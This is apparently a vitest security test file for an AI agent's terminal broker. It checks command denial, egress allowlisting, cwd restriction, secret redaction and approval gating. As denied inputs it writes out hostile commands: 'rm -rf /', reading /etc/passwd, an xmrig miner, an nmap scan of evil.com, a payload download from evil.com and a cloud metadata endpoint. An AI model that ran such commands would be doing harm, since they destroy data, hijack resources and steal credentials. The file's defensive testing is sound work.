import { describe, expect, it } from "vitest";
import { AppError } from "../../../packages/shared/src/index";
import {
  TerminalExecutionBroker,
  detectDangerousOperation,
  evaluateCommandPolicy,
  validateTerminalRequest,
  type TerminalRequestInput,
  type TerminalRuntime,
} from "../../../packages/agent-terminal/src/index";

function req(overrides: Partial<TerminalRequestInput> = {}): TerminalRequestInput {
  return {
    editorSessionId: "session-1",
    workspaceId: "workspace-1",
    projectId: "project-1",
    operationCategory: "test",
    executable: "npm",
    args: ["test"],
    cwd: "/workspace",
    envProfile: "sandbox",
    policyProfile: "frontend_development",
    ...overrides,
  };
}

class SafeFakeRuntime implements TerminalRuntime {
  readonly name = "safe-fake-runtime";
  calls = 0;
  cancelled: string[] = [];
  async execute(): Promise<{ exitCode: number; stdout: string; stderr: string; durationMs: number; timedOut: boolean }> {
    this.calls += 1;
    return { exitCode: 0, stdout: "ok token=abcdefghijklmnop AKIAIOSFODNN7EXAMPLE", stderr: "", durationMs: 10, timedOut: false };
  }
  async cancel(requestId: string): Promise<void> { this.cancelled.push(requestId); }
  async health(): Promise<{ ok: boolean; detail: string }> { return { ok: true, detail: "fake" }; }
}

describe("Phase 34 terminal security", () => {
  it("rejects shell strings, unauthorized commands, policy bypass attempts, cwd escapes and host/host-resource access", async () => {
    expect(() => validateTerminalRequest("npm test")).toThrow(AppError);
    expect(detectDangerousOperation(req({ executable: "bash" })).prohibited).toBe(true);
    expect(evaluateCommandPolicy(req({ executable: "curl" })).decision).toBe("deny");
    expect(evaluateCommandPolicy(req({ cwd: "/etc" })).decision).toBe("deny");
    expect(evaluateCommandPolicy(req(), [{ source: "platform", disabled: true }, { source: "agent_task" }]).decision).toBe("deny");
    expect(evaluateCommandPolicy(req(), [{ source: "admin", deniedExecutables: ["npm"] }, { source: "agent_task" }]).decision).toBe("deny");
    expect(detectDangerousOperation(req({ executable: "sh", args: ["-c", "rm -rf /"] })).prohibited).toBe(true);
    expect(detectDangerousOperation(req({ args: ["--config", "/etc/passwd"] })).prohibited).toBe(true);
    expect(detectDangerousOperation(req({ executable: "xmrig", args: ["stratum+tcp://pool"] })).prohibited).toBe(true);
    expect(detectDangerousOperation(req({ executable: "nmap", args: ["evil.com"] })).prohibited).toBe(true);
  });

  it("enforces network allowlist, metadata/private range denial, exfil checks and timeouts without executing denied commands", async () => {
    expect(evaluateCommandPolicy(req({ args: ["install", "https://registry.npmjs.org/pkg"] })).decision).toBe("allow");
    expect(evaluateCommandPolicy(req({ args: ["install", "http://169.254.169.254/latest"] })).code).toBe("EGRESS_DENIED");
    expect(evaluateCommandPolicy(req({ args: ["install", "https://evil.com/payload.tgz"] })).code).toBe("EGRESS_DENIED");
    expect(evaluateCommandPolicy(req({ args: ["install", "https://example.com/pkg"] })).code).toBe("EGRESS_DENIED");
    const runtime = new SafeFakeRuntime();
    const broker = new TerminalExecutionBroker(runtime);
    const denied = await broker.execute({ requestId: "r1", request: req({ executable: "sh", args: ["-c", "whoami"] }) });
    expect(denied.status).toBe("denied");
    expect(runtime.calls).toBe(0);
    const ok = await broker.execute({ requestId: "r2", request: req() });
    expect(ok.status).toBe("succeeded");
    expect(ok.redactedOutput).not.toContain("abcdefghijklmnop");
    expect(ok.redactedOutput).not.toContain("AKIAIOSFODNN7EXAMPLE");
    expect(ok.outputClassification).toBe("restricted");
    await broker.cancel("r2");
    expect(runtime.cancelled).toEqual(["r2"]);
    const approval = await broker.execute({ requestId: "r3", request: req({ policyProfile: "database_testing", executable: "prisma", operationCategory: "migration_dry_run", args: ["migrate", "diff"] }) });
    expect(approval.status).toBe("require_approval");
  });
});
